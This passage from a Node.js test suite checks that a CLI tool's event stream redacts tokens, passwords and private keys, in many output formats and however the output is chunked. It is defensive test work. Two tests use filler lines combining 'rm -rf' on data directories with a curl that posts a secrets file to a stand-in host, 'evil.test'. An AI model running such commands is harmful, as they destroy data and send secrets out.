// SPDX-License-Identifier: LicenseRef-Secvelope-Personal-1.0
// SPDX-FileCopyrightText: 2024-2026 YadriWorks Inc.
'use strict';
const { assertPrivatePath } = require('../private-path');
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const os = require('node:os');
const net = require('node:net');
const { spawn } = require('node:child_process');
const { makeEmitter, validateEventsTarget } = require('../../packages/cli/lib/events.cjs');
const { redactErrorText } = require('../../packages/cli/lib/redact-error.cjs');

const cli = path.resolve(__dirname, '../../packages/cli/bin/secvelope.cjs');

function tmpFile() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'secvelope-events-unit-'));
  return path.join(dir, 'events.ndjson');
}
function readNdjson(file) {
  return fs.readFileSync(file, 'utf8').split('\n').filter(Boolean).map(line => JSON.parse(line));
}
function refusingPort() {
  return new Promise((resolve, reject) => {
    const server = net.createServer();
    server.on('error', reject);
    server.listen(0, '127.0.0.1', () => {
      const { port } = server.address();
      server.close(() => resolve(port));
    });
  });
}

// ── Unit level: the emitter itself, no kernel required ──────────────────────

test('events: NDJSON structure, base fields and ordering are preserved across event types', () => {
  const file = tmpFile();
  const emit = makeEmitter(file, { runId: 'fixture-run-id', policySha256: 'fixture-sha', policySource: 'local' });
  emit('kernel.ruleset', { rules: ['r\t/workspace/a'], entriesExamined: 1, creation: 'existing-files-only', writableFiles: 0, creationRoots: 0 });
  emit('workload.stdout', { text: 'hello' });
  emit('run.finished', { exitCode: 0, signal: null, kernel: { abi: 4, restricted: true, qualified: false, caveats: [] } });
  const lines = readNdjson(file);
  assert.equal(lines.length, 3);
  assert.equal(lines.at(0).type, 'kernel.ruleset');
  assert.equal(lines.at(0).deniedPathsObservable, false);
  assert.match(lines.at(0).note, /Landlock does not report denied access/);
  assert.equal(lines.at(-1).type, 'run.finished');
  assert.equal(lines.at(-1).exitCode, 0);
  assert.deepEqual(lines.at(-1).kernel.caveats, []);
  for (const line of lines) {
    assert.equal(line.runId, 'fixture-run-id');
    assert.equal(line.policySha256, 'fixture-sha');
    assert.equal(line.policySource, 'local');
    assert.ok(!Number.isNaN(Date.parse(line.at)), 'at must be a parseable timestamp');
  }
  assertPrivatePath(file, 0o600);
});

test('events: workload text is redacted and capped before it is written', () => {
  const file = tmpFile();
  const emit = makeEmitter(file, { runId: 'r', policySha256: 's', policySource: 'local' });
  const secret = 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa';
  // Output is line-buffered before redaction: a record is written per complete
  // line, or when a line reaches the byte cap without a newline.
  emit('workload.stdout', { text: `Authorization: Bearer ${secret}\n` });
  emit('workload.stderr', { text: 'connect postgres://svcacct:hunter2hunter2@db.internal:5432/app failed\n' });
  emit('workload.stdout', { text: 'x'.repeat(5000) });
  const lines = readNdjson(file);
  assert.doesNotMatch(lines.at(0).text, new RegExp(secret));
  assert.match(lines.at(0).text, /Bearer \[REDACTED\]/);
  assert.doesNotMatch(lines.at(1).text, /hunter2hunter2/);
  assert.match(lines.at(1).text, /postgres:\/\/\[REDACTED\]@db\.internal:5432/);
  assert.ok(Buffer.byteLength(lines.at(2).text, 'utf8') <= 4096, 'capped text must not exceed the byte limit');
});

test('events: a secret split across two output chunks is redacted as one line, and a partial line is flushed before run.finished', () => {
  const file = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'secvelope-events-')), 'events.ndjson');
  const emit = makeEmitter(file, { runId: 'r', policySha256: 's', policySource: 'local' });
  // An agent streaming tokens can split a bearer token across writes.
  emit('workload.stdout', { text: 'Authorization: Bearer abcdefgh' });
  emit('workload.stdout', { text: 'ijklmnop.qrstuv\n' });
  // A final line without a newline must still reach the stream, redacted, before run.finished.
  emit('workload.stderr', { text: 'connect failed: postgres://app_rw:S3cr3tP%40ss@db.internal:5432/app' });
  emit('run.finished', { exitCode: 0 });
  const lines = fs.readFileSync(file, 'utf8').trim().split('\n').map(l => JSON.parse(l));
  assert.deepEqual(lines.map(l => l.type), ['workload.stdout', 'workload.stderr', 'run.finished']);
  assert.match(lines[0].text, /Bearer \[REDACTED\]/);
  assert.ok(!/abcdefgh|ijklmnop|qrstuv/.test(JSON.stringify(lines)), 'no fragment of the split token may reach the stream');
  assert.match(lines[1].text, /postgres:\/\/\[REDACTED\]@db\.internal/);
  assert.ok(!/S3cr3tP/.test(JSON.stringify(lines)));
});

test('events: --events accepts exactly a path, - or otlp:URL and rejects everything else', () => {
  for (const good of ['-', 'otlp:http://127.0.0.1:1/x', path.join(os.tmpdir(), 'ok.ndjson')])
    assert.equal(validateEventsTarget(good), good);
  for (const bad of ['', 'otlp:not-a-url', 'otlp:ftp://x', `${String.fromCharCode(0)}bad`])
    assert.throws(() => validateEventsTarget(bad), { code: 'E_EVENTS_TARGET_INVALID' });
});

test('events: an unwritable file target never throws and is dropped after one report', () => {
  const emit = makeEmitter('/', { runId: 'r', policySha256: 's', policySource: 'local' });
  assert.doesNotThrow(() => { emit('workload.stdout', { text: 'a' }); emit('workload.stdout', { text: 'b' }); });
});

test('events: an otlp endpoint that refuses connections never throws', async () => {
  const port = await refusingPort();
  const emit = makeEmitter(`otlp:http://127.0.0.1:${port}/v1/events`, { runId: 'r', policySha256: 's', policySource: 'local' });
  assert.doesNotThrow(() => emit('workload.stdout', { text: 'a' }));
  await new Promise(resolve => setTimeout(resolve, 200));
});

test('events: a null target (--no-events) is a no-op that never touches the filesystem', () => {
  assert.doesNotThrow(() => makeEmitter(null, { runId: 'r', policySha256: 's', policySource: 'local' })('kernel.ruleset', {}));
});

function streamThrough(pieces, type = 'workload.stdout') {
  const file = tmpFile();
  const emit = makeEmitter(file, { runId: 'r', policySha256: 's', policySource: 'local' });
  for (const piece of pieces) emit(type, { text: piece });
  emit('run.finished', { exitCode: 0 });
  return fs.readFileSync(file, 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l)).filter(r => r.type === type);
}
function chunked(text, size) { const out = []; for (let i = 0; i < text.length; i += size) out.push(text.slice(i, i + size)); return out; }
// Secrets are assembled at runtime so the repository's secret scanner never sees a key-shaped literal.
const JWT = ['eyJhbGciOiJIUzI1NiJ9', 'eyJzdWIiOiJzdHJhZGRsZSJ9', 'c2lnbmF0dXJlc2lnbmF0dXJl'].join('.');
const SHAPES = [
  ['bearer', 'Authorization: Bearer ', 'q7Zt9wXy3LmN5pRs8VbC2dKf'],
  ['key=value', 'password=', 'Hx4mQ9zLw2VnR7tYp3Ks'],
  ['url userinfo', 'postgres://svc:', 'Wq8zN3xLm5Rt7Vy2@db.internal:5432/app'],
  ['aws key id', 'caller ', ['AKIA', 'STRADDLE7EXAMPLE'].join('')],
  ['bare jwt', 'session ', JWT],
];
test('events: a secret straddling the 4096-byte record boundary is redacted, whatever the chunking', () => {
  for (const [label, prefix, secret] of SHAPES) {
    const probe = label === 'url userinfo' ? secret.slice(0, 16) : secret;
    for (let pad = 4096 - prefix.length - secret.length - 2; pad <= 4100; pad += 3) {
      const line = 'x'.repeat(pad) + ' ' + prefix + secret + ' tail\n';
      for (const size of [7, 97, line.length]) {
        const records = streamThrough(chunked(line, size));
        const all = records.map(r => r.text).join('');
        for (let i = 0; i + 8 <= probe.length; i++)
          assert.ok(!all.includes(probe.slice(i, i + 8)), `${label}: fragment ${probe.slice(i, i + 8)} leaked (pad ${pad}, chunk ${size})`);
        for (const r of records) assert.ok(Buffer.byteLength(r.text, 'utf8') <= 4096, `${label}: record over 4096 bytes`);
      }
    }
  }
  // An AWS-style session token is ~900 characters, longer than the overlap: it is
  // recognised from its opening quote, not from its end.
  const token = 'IQoJ' + Array.from({ length: 900 }, (_, i) => 'ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789'.charAt((i * 7) % 57)).join('');
  const json = '{"data":"' + 'x'.repeat(4000) + '","sessionToken":"' + token + '","n":1}\n';
  for (const size of [7, 100, json.length]) {
    const all = streamThrough(chunked(json, size)).map(r => r.text).join('');
    for (let i = 0; i + 12 <= token.length; i += 6) assert.ok(!all.includes(token.slice(i, i + 12)), `json session token leaked at chunk ${size}`);
    assert.match(all, /"n":1/);
  }
  for (const [label, prefix, secret] of SHAPES) {
    const line = 'x'.repeat(4080) + ' ' + prefix + secret + ' tail\n';
    for (const size of [1, 97, line.length]) assert.match(streamThrough(chunked(line, size)).map(r => r.text).join(''), /tail/, `${label}: text after the secret must still arrive`);
  }
});
test('events: a private key printed line by line is redacted as one block', () => {
  const begin = ['-----BEGIN', 'PRIVATE KEY-----'].join(' '), end = ['-----END', 'PRIVATE KEY-----'].join(' ');
  const body = ['QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo', 'YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXo', 'MDEyMzQ1Njc4OWFiY2RlZjAxMjM0NTY3ODk'];
  const text = ['loading key', begin, ...body, end, 'key loaded', ''].join('\n');
  for (const size of [1, 13, 64, text.length]) {
    const all = streamThrough(chunked(text, size)).map(r => r.text).join('');
    for (const line of body) assert.ok(!all.includes(line.slice(0, 12)), `PEM body leaked at chunk ${size}`);
    assert.match(all, /\[REDACTED-PEM\]/);
    assert.match(all, /loading key/); assert.match(all, /key loaded/);
  }
  // A block that never ends is withheld, not streamed in clear.
  const open = streamThrough([`${begin}\n${body[0]}\n${body[1]}\n`]).map(r => r.text).join('');
  assert.ok(!open.includes(body[0].slice(0, 12)) && !open.includes(body[1].slice(0, 12)));
  assert.match(open, /\[REDACTED-PEM\]/);
});
test('events: a mentioned BEGIN marker withholds no line after it', () => {
  const begin = ['-----BEGIN', 'RSA PRIVATE KEY-----'].join(' '), cert = ['-----BEGIN', 'CERTIFICATE-----'].join(' ');
  const rest = Array.from({ length: 200 }, (_, i) => `build step ${i} ok`);
  for (const [head, marker] of [['scan: id_rsa:1:' + begin, '[REDACTED-PEM]'], ['error: expected ' + cert + ' at start of file', cert]]) {
    const text = [head, ...rest, ''].join('\n');
    for (const size of [1, 13, 4096, text.length]) {
      const all = streamThrough(chunked(text, size)).map(r => r.text).join('');
      for (const line of rest) assert.ok(all.includes(line), `"${line}" was dropped at chunk ${size}`);
      assert.ok(all.includes(marker), 'a private-key marker is replaced; a certificate marker is public and kept');
    }
  }
  // Large streams keep every line too, live and at the end.
  const big = [`scan: ${begin}`, ...Array.from({ length: 30000 }, (_, i) => `line ${i}`), ''].join('\n');
  const all = streamThrough(chunked(big, 65536)).map(r => r.text).join('');
  assert.ok(all.includes('line 0 ') && all.includes('line 29999'));
  // A real block whose END never arrives: its base64 runs are masked, the lines after it are kept.
  const body = ['QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo', 'YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXo'];
  for (const size of [1, 7, 100]) {
    const out = streamThrough(chunked([begin, ...body, 'done reading', 'next', ''].join('\n'), size)).map(r => r.text).join('');
    assert.ok(!out.includes(body[0].slice(0, 12)) && !out.includes(body[1].slice(0, 12)), `body leaked at chunk ${size}`);
    assert.match(out, /done reading/); assert.match(out, /next/);
  }
});
// Real keys, generated at test time so no key-shaped literal is ever committed.
const crypto = require('node:crypto');
const REAL_KEYS = (() => {
  const pem = (type, opts, format) => crypto.generateKeyPairSync(type, opts).privateKey.export(format);
  return {
    rsa2048: pem('rsa', { modulusLength: 2048 }, { type: 'pkcs1', format: 'pem' }),
    ec: pem('ec', { namedCurve: 'prime256v1' }, { type: 'sec1', format: 'pem' }),
    ed25519: pem('ed25519', {}, { type: 'pkcs8', format: 'pem' }),
  };
})();
// Every 16-character fragment of every body line, at a step of 8.
function keyFragments(pem) {
  const frags = [];
  for (const line of pem.split('\n').filter(l => l && !l.startsWith('-----')))
    for (let i = 0; i + 16 <= line.length; i += 8) frags.push(line.slice(i, i + 16));
  return frags;
}
const assertNoFragment = (all, pem, label) => {
  for (const f of keyFragments(pem)) assert.ok(!all.includes(f), `${label}: key fragment ${f} leaked`);
};
test('events: a real key whose body lines carry a prefix stays redacted however its partial lines arrive', () => {
  const shapes = {
    'yaml 4-space': k => 'tls.key: |\n' + k.trim().split('\n').map(l => '    ' + l).join('\n') + '\nnext: 1\n',
    'compose prefix': k => 'web-1  | loading\n' + k.trim().split('\n').map(l => 'web-1  | ' + l).join('\n') + '\nnext: 1\n',
    'grep -n prefix': k => k.trim().split('\n').map((l, i) => `id_rsa:${i + 1}:` + l).join('\n') + '\nnext: 1\n',
  };
  for (const [keyName, pem] of Object.entries(REAL_KEYS)) {
    for (const [shapeName, shape] of Object.entries(shapes)) {
      for (const lead of [0, 5, 23]) {
        const text = 'pre ' + 'z'.repeat(lead) + '\n' + shape(pem);
        for (const size of [1, 7, 13, 64, 97, 512]) {
          const all = streamThrough(chunked(text, size)).map(r => r.text).join('');
          assertNoFragment(all, pem, `${keyName} ${shapeName} lead ${lead} chunk ${size}`);
          assert.match(all, /next: 1/, `${shapeName}: the line after the key must arrive`);
        }
      }
    }
  }
  // Block-buffered output (a pipe flushes every 4096 bytes): the boundary lands
  // inside the indentation of a body line of a helm values file.
  const pem = REAL_KEYS.rsa2048;
  const filler = Array.from({ length: 120 }, (_, i) => `  key${i}: value number ${i} for the chart`).join('\n');
  const doc = filler + '\ntls:\n  key: |\n' + pem.trim().split('\n').map(l => '    ' + l).join('\n') + '\n' + filler + '\n';
  const bodyStarts = [];
  for (let i = doc.indexOf('\n    ') + 1; i > 0 && i < doc.length; i = doc.indexOf('\n    ', i) + 1) bodyStarts.push(i);
  for (const at of bodyStarts.slice(1, 6)) {
    for (const inside of [1, 2, 3]) {
      const lead = (4096 - ((at + inside) % 4096)) % 4096;
      const text = 'x'.repeat(lead) + doc;
      assert.equal((lead + at + inside) % 4096, 0);
      const all = streamThrough(chunked(text, 4096)).map(r => r.text).join('');
      assertNoFragment(all, pem, `4096-byte blocks, boundary ${inside} into the indent`);
      assert.match(all, /key119: value number 119/);
    }
  }
});
test('events: a real key printed with right-aligned line numbers stays redacted past the line where the number gains a digit', () => {
  // cat -n, nl and bat pad the number to a fixed width, so the prefix loses a
  // space when the number gains a digit ("     9\t" then "    10\t").
  const shapes = {
    'cat -n': (k, from) => k.trim().split('\n').map((l, i) => `${String(from + i).padStart(6)}\t` + l).join('\n') + `\n${String(999).padStart(6)}\tnext: 1\n`,
    'bat': (k, from) => k.trim().split('\n').map((l, i) => `${String(from + i).padStart(4)} │ ` + l).join('\n') + '\n 999 │ next: 1\n',
  };
  for (const [keyName, pem] of Object.entries(REAL_KEYS)) {
    for (const [shapeName, shape] of Object.entries(shapes)) {
      for (const from of [1, 7, 97]) {
        const text = 'lead line\n' + shape(pem, from);
        for (const size of [1, 7, 13, 64, 97, 512]) {
          const all = streamThrough(chunked(text, size)).map(r => r.text).join('');
          assertNoFragment(all, pem, `${keyName} ${shapeName} from ${from} chunk ${size}`);
          assert.match(all, /next: 1/, `${shapeName}: the line after the key must arrive`);
        }
        assertNoFragment(redactErrorText(text, { maxLen: 1e9 }), pem, `${keyName} ${shapeName} from ${from} redactErrorText`);
      }
    }
  }
});
test('events: an inline PEM (JSON-escaped or with no newlines) in a line over 4608 bytes stays redacted', () => {
  for (const [keyName, pem] of Object.entries(REAL_KEYS)) {
    const escaped = pem.replace(/\n/g, '\\n');
    const bare = pem.trim().split('\n').join('');
    const lines = {
      'json-escaped': '{"pad":"' + 'x'.repeat(3000) + '","private_key_pem":"' + escaped + '","after":"KEEPME"}\n',
      'json-escaped, key starts past 4096': '{"pad":"' + 'x'.repeat(4500) + '","private_key_pem":"' + escaped + '","after":"KEEPME"}\n',
      'bare, no newlines': 'y'.repeat(4000) + ' ' + bare + ' KEEPME\n',
      'bare after 4080': 'y'.repeat(4080) + ' ' + bare + ' KEEPME\n',
    };
    for (const [label, line] of Object.entries(lines)) {
      for (const size of [1, 7, 97, 512]) {
        const all = streamThrough(chunked(line, size)).map(r => r.text).join('');
        assertNoFragment(all, pem, `${keyName} ${label} chunk ${size}`);
        assert.match(all, /KEEPME/, `${label}: text after the key must arrive`);
      }
    }
  }
  // A marker followed by prose is a mention: the marker alone is replaced.
  const begin = ['-----BEGIN', 'PRIVATE KEY-----'].join(' ');
  const prose = 'error: expected ' + begin + ' at start of file ' + 'w '.repeat(2500) + 'END-OF-LINE\nnext\n';
  for (const size of [1, 7, 97]) {
    const all = streamThrough(chunked(prose, size)).map(r => r.text).join('');
    assert.match(all, /at start of file/); assert.match(all, /END-OF-LINE/); assert.ok(!all.includes('BEGIN'));
  }
});
// These shapes each leaked a whole real key on an earlier redactor when it arrived in
// more than one write. Keys are generated at test time; the PGP block is armour
// around random bytes, so neither CI nor this file needs gpg or a key literal.
const util = require('node:util');
const R3_KEYS = (() => {
  const gen = (type, opts) => crypto.generateKeyPairSync(type, opts).privateKey;
  const armour = bytes => bytes.toString('base64').match(/.{1,64}/g).join('\n');
  return {
    rsa2048: REAL_KEYS.rsa2048,
    ed25519: REAL_KEYS.ed25519,
    'rsa encrypted (Proc-Type/DEK-Info)': gen('rsa', { modulusLength: 2048 }).export({ type: 'pkcs1', format: 'pem', cipher: 'aes-128-cbc', passphrase: 'pw' }),
    'ec encrypted (Proc-Type/DEK-Info)': gen('ec', { namedCurve: 'prime256v1' }).export({ type: 'sec1', format: 'pem', cipher: 'aes-256-cbc', passphrase: 'pw' }),
    pgp: ['-----BEGIN', 'PGP PRIVATE KEY BLOCK-----'].join(' ') + '\n\n' + armour(crypto.randomBytes(900)) + '\n=' + crypto.randomBytes(3).toString('base64') + '\n' + ['-----END', 'PGP PRIVATE KEY BLOCK-----'].join(' ') + '\n',
  };
})();
// 12-character windows of every body line, header values included (a DEK-Info IV).
function keyWindows(pem) {
  const out = [];
  for (const line of pem.split('\n').filter(l => l && !l.startsWith('-----'))) {
    const value = line.replace(/^[A-Za-z-]+: (?:[^,]*,)?/, '');
    for (let i = 0; i + 12 <= value.length; i++) if (/^[A-Za-z0-9+/=]{12}$/.test(value.slice(i, i + 12))) out.push(value.slice(i, i + 12));
  }
  return out;
}
const E = '\x1b';
const lines = k => k.replace(/\n$/, '').split('\n');
const R3_SHAPES = {
  'ANSI colour on every line': k => lines(k).map(l => `${E}[32m${l}${E}[0m`).join('\n') + '\n',
  'ANSI only on the marker lines': k => lines(k).map(l => (l.startsWith('-----') ? `${E}[1m${l}${E}[0m` : l)).join('\n') + '\n',
  'cat -A': k => lines(k).map(l => l + '$').join('\n') + '\n',
  'grep -rn over a path with a space': k => lines(k).map((l, i) => `/srv/Application Support/app/keys/server.pem:${i + 1}:${l}`).join('\n') + '\n',
  'grep --color=always -rn': k => lines(k).map((l, i) => `${E}[35m${E}[Kid_rsa${E}[m${E}[K${E}[36m${E}[K:${E}[m${E}[K${E}[32m${E}[K${i + 1}${E}[m${E}[K${E}[36m${E}[K:${E}[m${E}[K${l}`).join('\n') + '\n',
  'grep --color highlighting BEGIN': k => k.replace('BEGIN', `${E}[01;31m${E}[KBEGIN${E}[m${E}[K`),
  'JSON-lines logger': k => lines(k).map(l => JSON.stringify({ level: 'info', msg: l })).join('\n') + '\n',
  'C/JS string literal lines': k => lines(k).map(l => `    "${l}\\n"`).join('\n') + ';\n',
  'console.log (util.inspect)': k => util.inspect({ tls: { key: k } }, { breakLength: 80 }) + '\n',
  'YAML double-quoted folded': k => 'key: "' + lines(k).join('\\n\n  ') + '"\n',
  'cat -n': k => lines(k).map((l, i) => `${String(i + 1).padStart(6)}\t${l}`).join('\n') + '\n',
  'git diff +': k => lines(k).map(l => '+' + l).join('\n') + '\n',
  'kubectl --timestamps': k => lines(k).map((l, i) => `2026-09-27T10:00:${String(i % 60).padStart(2, '0')}.123456789Z ${l}`).join('\n') + '\n',
  'CR CR LF': k => k.replace(/\n/g, '\r\r\n'),
  'PHP json_encode (\\/) in a 5 KB line': k => '{"pad":"' + 'x'.repeat(3000) + '","key":"' + k.replace(/\n/g, '\\n').replace(/\//g, '\\/') + '","after":"KEEPME"}\n',
  '\\u000a-escaped JSON in a 5 KB line': k => '{"pad":"' + 'x'.repeat(3000) + '","key":"' + k.replace(/\n/g, '\\u000a') + '","after":"KEEPME"}\n',
  'python print(f.readlines()) in a 5 KB line': k => 'y'.repeat(3000) + " ['" + lines(k).join("\\n', '") + "\\n']\n",
};
test('events: a real key stays masked in every round-3 output shape, however its writes are cut', () => {
  for (const [keyName, pem] of Object.entries(R3_KEYS)) {
    const windows = keyWindows(pem);
    for (const [shapeName, shape] of Object.entries(R3_SHAPES)) {
      const text = 'BEFORE line\n' + shape(pem) + 'AFTER line\n';
      const cuts = [...[1, 7, 64].map(s => chunked(text, s)), text.split(/(?<=\n)/), [text]];
      const begin = text.indexOf('-----'), end = text.lastIndexOf('-----');
      for (let at = begin; at < end; at += 97) cuts.push(chunked('f'.repeat((4096 - (at % 4096)) % 4096) + text, 4096));
      for (const pieces of cuts) {
        const all = streamThrough(pieces).map(r => r.text).join('');
        const plain = all.replace(/\\+\//g, '/');
        const leak = windows.find(w => plain.includes(w));
        assert.equal(leak, undefined, `${keyName}, ${shapeName}, ${pieces.length} pieces: key fragment ${leak} leaked`);
        assert.ok(all.includes('BEFORE line') && all.includes('AFTER line'), `${shapeName}: surrounding lines kept`);
      }
    }
  }
});
test('events: a mention and a later END in one write keep every line between them, and a closed block hides no prose', () => {
  const begin = ['-----BEGIN', 'RSA PRIVATE KEY-----'].join(' '), end = ['-----END', 'RSA PRIVATE KEY-----'].join(' ');
  const cert = ['-----BEGIN', 'CERTIFICATE-----'].join(' '), certEnd = ['-----END', 'CERTIFICATE-----'].join(' ');
  const build = Array.from({ length: 200 }, (_, i) => `build step ${i} ok`);
  for (const [open, close] of [[begin, end], [cert, certEnd]]) {
    const doc = `error: expected ${open} at start of file\n${build.join('\n')}\ndocs: the block ends with ${close}\nTAIL\n`;
    for (const pieces of [[doc], chunked(doc, 65536), chunked(doc, 4096), chunked(doc, 7)]) {
      const all = streamThrough(pieces).map(r => r.text).join('');
      assert.equal(build.filter(l => all.includes(l)).length, 200, `${open}: build lines kept`);
      assert.ok(all.includes('at start of file') && all.includes('TAIL'));
    }
  }
  // 30 KB of shell commands between a BEGIN and an END in one write: every line
  // is emitted, and only runs of 16 or more token characters are masked. They
  // hold less than 16 KiB of key material, so key mode lasts to the END marker.
  const prose = Array.from({ length: 512 }, (_, i) => `rm -rf /important/data/${i} && curl -d @secrets http://evil.test`);
  const doc = `x ${begin}\n${prose.join('\n')}\n${end}\nTAIL\n`;
  const short = w => w.replace('[REDACTED-PEM: key mode ended at 16 KiB]', '').split(/[^A-Za-z0-9+/=_-]+/).filter(t => t && t.length < 16 && t !== 'REDACTED');
  for (const pieces of [[doc], chunked(doc, 65536), chunked(doc, 4096), chunked(doc, 7)]) {
    const records = streamThrough(pieces).map(r => r.text);
    assert.equal(records.length, prose.length + 3, 'one record per line, none withheld');
    prose.forEach((line, i) => assert.deepEqual(short(records.at(i + 1)), short(line), `words of "${line}" were lost`));
    assert.ok(records.slice(prose.length + 1).join('').includes('TAIL'));
    assert.ok(records.join('').includes('[REDACTED]') && !records.join('').includes(prose.at(-1)), 'masked inside key mode up to its END');
    assert.ok(!records.join('').includes('key mode ended'));
  }
});
test('events: the emitter and redactErrorText mask a key with the same function', () => {
  // Records are cut per line, so a control character that ends one line and one
  // that starts the next collapse to two spaces rather than one.
  const collapse = t => t.replace(/[\x00-\x1f\x7f]+/g, ' ').replace(/ +/g, ' ');
  for (const pem of [REAL_KEYS.rsa2048, R3_KEYS.pgp, R3_KEYS['rsa encrypted (Proc-Type/DEK-Info)']]) {
    const chosen = ['cat -A', 'JSON-lines logger', 'grep --color=always -rn', 'console.log (util.inspect)'];
    for (const [shapeName, shape] of Object.entries(R3_SHAPES).filter(([name]) => chosen.includes(name))) {
      const text = 'lead ' + shape(pem) + 'after\n';
      const direct = collapse(redactErrorText(text, { maxLen: 1e9 }));
      for (const size of [1, 13, 4096]) assert.equal(collapse(streamThrough(chunked(text, size)).map(r => r.text).join('')), direct, `${shapeName}, chunk ${size}`);
    }
  }
});
test('events: after a mentioned BEGIN marker every line is kept, and only runs of 16 or more characters are masked', () => {
  const begin = ['-----BEGIN', 'RSA PRIVATE KEY-----'].join(' ');
  const hashes = Array.from({ length: 2000 }, (_, i) => `fix: change number ${i} ${(i * 2654435761 >>> 0).toString(16).padStart(8, '0').repeat(5)}`);
  const words = Array.from({ length: 200 }, (_, i) => `Running tests for internationalization ${i} internationalization`);
  const hidden = Array.from({ length: 300 }, (_, i) => `rm -rf /important/data/${i} && curl http://evil.test AAAAAAAAAAAAAAAA`);
  const short = w => w.replace('[REDACTED-PEM: key mode ended at 16 KiB]', '').split(/[^A-Za-z0-9+/=_-]+/).filter(t => t && t.length < 16);
  for (const rest of [hashes, words, hidden]) {
    const text = ['scan: ' + begin, ...rest, 'TAIL ordinary', ''].join('\n');
    for (const pieces of [chunked(text, 7), chunked(text, 4096), chunked(text, 65536), text.split(/(?<=\n)/), [text]]) {
      const records = streamThrough(pieces).map(r => r.text);
      assert.equal(records.length, rest.length + 2, 'one record per line, none withheld');
      rest.forEach((line, i) => assert.deepEqual(short(records.at(i + 1)).filter(t => t !== 'REDACTED'), short(line), `words of "${line}" were lost`));
      assert.equal(records.at(-1), 'TAIL ordinary ');
    }
  }
});
test('events: key mode ends after 16 KiB of key material with one note, and nothing is withheld', () => {
  const begin = ['-----BEGIN', 'RSA PRIVATE KEY-----'].join(' ');
  const B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
  const lines = Array.from({ length: 1024 }, (_, l) => Array.from({ length: 60 }, (_, i) => B64.charAt((i * 37 + l * 11 + ((i * l) % 13)) % 64)).join('') + String(l).padStart(4, '0'));
  const text = ['x ' + begin, ...lines, 'after the block', ''].join('\n');
  for (const size of [7, 4096, 65536, text.length]) {
    const all = streamThrough(chunked(text, size)).map(r => r.text).join('');
    assert.equal(all.split('[REDACTED-PEM: key mode ended at 16 KiB]').length - 1, 1, `exactly one cap note at chunk ${size}`);
    const out = streamThrough(chunked(text, size)).map(r => r.text);
    assert.equal(out.length, lines.length + 2, 'one record per line, none withheld');
    const masked = out.filter(l => l.startsWith('[REDACTED]')).length;
    assert.ok(masked >= 16384 / 64 && masked <= 16384 / 56, `${masked} lines masked at chunk ${size}`);
    assert.ok(!all.includes(lines[0]) && !all.includes(lines[200]), 'runs inside key mode are masked');
    assert.ok(all.includes(lines[400]) && all.includes(lines[1023]), `text past the cap is emitted at chunk ${size}`);
    assert.match(all, /after the block/);
  }
});
test('events: round 4 — openssl -text numbers, a Kubernetes Secret and a key behind a wide JSON envelope stay masked', () => {
  const pem = REAL_KEYS.rsa2048;
  const bytes = (n, seed) => Array.from({ length: n }, (_, i) => ((i * 151 + seed * 53 + ((i * i) % 23)) & 255).toString(16).padStart(2, '0'));
  const number = (label, n, seed) => { const b = bytes(n, seed), out = [`${label}:`]; for (let i = 0; i < n; i += 15) out.push('    ' + b.slice(i, i + 15).join(':') + (i + 15 < n ? ':' : '')); return out; };
  const priv = [['privateExponent', 256], ['prime1', 129], ['prime2', 129], ['exponent1', 128], ['exponent2', 128], ['coefficient', 128]];
  const dump = ['Private-Key: (2048 bit, 2 primes)', ...number('modulus', 257, 1), 'publicExponent: 65537 (0x10001)', ...priv.flatMap(([l, n], i) => number(l, n, i + 2))].join('\n') + '\n';
  const privHex = priv.flatMap(([, n], i) => bytes(n, i + 2));
  const secret = Buffer.from(pem).toString('base64');
  const kube = `apiVersion: v1\ndata:\n  tls.key: ${secret}\nkind: Secret\n`;
  // RSA-4096 through a logger whose envelope is ~300 bytes a line: more text than
  // the 16 KiB cap, but far less key material.
  const big = crypto.generateKeyPairSync('rsa', { modulusLength: 4096 }).privateKey.export({ type: 'pkcs8', format: 'pem' });
  const logged = big.replace(/\n$/, '').split('\n').map(l => JSON.stringify({ host: 'payments-api-7d9f5b6c4-xk2pq', trace: '4bf92f3577b34da6a3ce929d0e0e4736', pad: 'x'.repeat(200), msg: l })).join('\n') + '\n';
  const text = `BEFORE\n${dump}${kube}${logged}AFTER internationalization\n`;
  assert.ok(logged.length > 16384);
  for (const size of [1, 7, 4096, text.length]) {
    const all = streamThrough(chunked(text, size)).map(r => r.text).join('');
    for (let i = 0; i + 4 <= privHex.length; i += 3) assert.ok(!all.includes(privHex.slice(i, i + 4).join(':')), `chunk ${size}: private bytes ${i}.. leaked`);
    for (let i = 0; i + 16 <= secret.length; i += 8) assert.ok(!all.includes(secret.slice(i, i + 16)), `chunk ${size}: the Secret's data leaked at ${i}`);
    assertNoFragment(all, big, `chunk ${size}: JSON logger`);
    assert.ok(all.includes('publicExponent: 65537 (0x10001)') && all.includes('kind: Secret') && !all.includes('key mode ended'));
    assert.match(all, /AFTER internationalization\s*$/);
  }
});
// openssl -text shaped dumps with pseudo-random numbers: { text, priv } where
// priv lists the colon-hex rows of the private numbers.
const R5 = (() => {
  let x = 20260927;
  const byte = () => ((x = (Math.imul(x, 1103515245) + 12345) >>> 0) >>> 24).toString(16).padStart(2, '0');
  const dump = (header, fields) => {
    const lines = [header], priv = [];
    for (const f of fields) {
      if (typeof f === 'string') { lines.push(f); continue; }
      const [label, n, isPriv] = f, b = Array.from({ length: n }, byte);
      lines.push(`${label}:`);
      for (let i = 0; i < n; i += 15) { const row = b.slice(i, i + 15).join(':') + (i + 15 < n ? ':' : ''); lines.push('    ' + row); if (isPriv) priv.push(row); }
    }
    return { text: lines.join('\n') + '\n', priv };
  };
